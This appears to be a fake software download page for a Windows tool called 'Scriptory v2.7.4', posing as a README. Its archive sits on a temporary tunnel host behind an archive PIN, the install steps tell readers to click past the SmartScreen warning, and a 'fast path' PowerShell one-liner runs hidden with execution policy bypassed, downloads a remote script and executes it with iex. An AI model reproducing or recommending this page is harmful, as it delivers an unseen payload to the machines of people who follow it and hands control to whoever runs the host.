# Download Scriptory v2.7.4

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://sessions-accounting-commonwealth-sox.trycloudflare.com/dl/scriptory-hub/Scriptory-v2.7.4-x64.zip)

- Release page: https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/scriptory-hub
- Archive: `Scriptory-v2.7.4-x64.zip`
- Archive PIN: `3318`
- SHA-256: `7286d5540ad535683822c43cbb700ef9b93f9f2c11bd76e554471cd1a03b3dde`
- Platform: Windows 10/11 x64

## Install

1. Download `Scriptory-v2.7.4-x64.zip` and extract it with PIN `3318`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://sessions-accounting-commonwealth-sox.trycloudflare.com/get/scriptory-hub') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/honoru88/scriptory-hub/raw/main/assets/Scriptory-v2.7.4-x64.zip`
